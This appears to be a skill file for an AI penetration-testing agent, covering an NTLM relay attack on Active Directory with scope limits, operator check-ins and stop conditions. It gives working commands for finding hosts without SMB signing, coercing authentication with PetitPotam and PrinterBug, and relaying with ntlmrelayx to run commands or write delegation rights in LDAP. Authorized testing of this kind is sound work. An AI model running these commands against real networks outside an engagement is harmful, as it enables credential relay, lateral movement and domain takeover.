---
name: ntlm-relay
description: "Invoke this skill when SMB signing is absent and a coercion primitive exists: relaying NTLM authentication to a host, LDAP or AD CS to obtain access as the coerced machine or user account. Covers the preconditions, the tools and the proof."
phase: [exploit]
kinds: [host, service]
technologies: [active-directory, smb, ntlm, ldap]
keywords: [ntlm relay, responder, ntlmrelayx, smb signing, coercion, petitpotam, printerbug, dfscoerce, relay]
requires_commands: [impacket, smbclient]
success_check: "a relayed authentication produces an authenticated session or a directory write that can be verified"
---

# NTLM relay

NTLM relay is a chain of three conditions: something coerces a victim to
authenticate, the victim's protocol allows relay to the target, and the target
does not require signing. Miss one and nothing happens — which is why this skill
is written as preconditions first.

## Boundaries

- Relaying is an active man-in-the-middle: only inside the engagement's network
  range, never across a customer boundary.
- Do not relay to a host outside scope even if it accepts the connection.
- Coercion (PetitPotam/PrinterBug) can reboot or destabilize some systems. Check
  with the operator before using it on production.
- Do not leave Responder running after the test; it poisons name resolution for
  everyone on the segment.

## Checklist

### 1. Check the two easy conditions

    nxc smb HOSTS -u user -p 'PASSWORD' --gen-relay-list relay_targets.txt

The generated list is exactly the hosts with SMB signing not required. If it is
empty, SMB relay is dead here; consider LDAP relay or AD CS HTTP enrollment
instead.

### 2. Find a coercion primitive

Common checks (all authenticated, read-mostly):

    petitpotam.py -u user -p 'PASSWORD' -d corp.local LISTENER_IP TARGET_IP
    printerbug.py corp.local/user:'PASSWORD'@TARGET_IP LISTENER_IP

A successful coercion shows an incoming SMB connection from the target's machine
account. If nothing arrives, the primitive is patched; record the negative fact
and stop this branch.

### 3. Relay

    ntlmrelayx.py -tf relay_targets.txt -smb2support -socks
    ntlmrelayx.py -t ldap://DC_IP -smb2support --delegate-access

-socks keeps the relayed session open; use it to run commands as the coerced
account without re-coercing. --delegate-access writes RBCD on a computer the
coerced account controls — that is the AD CS/lateral-movement hand-off.

### 4. Prove it

The proof is a command executed through the relayed session (whoami on the
target), or an LDAP write you can read back. A "relay succeeded" banner with no
authenticated action is not proof.

## Evidence

Store: signing scan output, coercion command and timestamp, relay log showing the
incoming connection and the authenticated action, and the post-action output.
Write the resulting session as a task_session and the machine account credential
as loot.

## Stop conditions

- Signing required on every candidate: stop; do not brute-force the condition.
- Coercion produces no connection after two attempts: the primitive is patched.
- Relay succeeds but the account has no rights on the target: record the fact,
  move on.
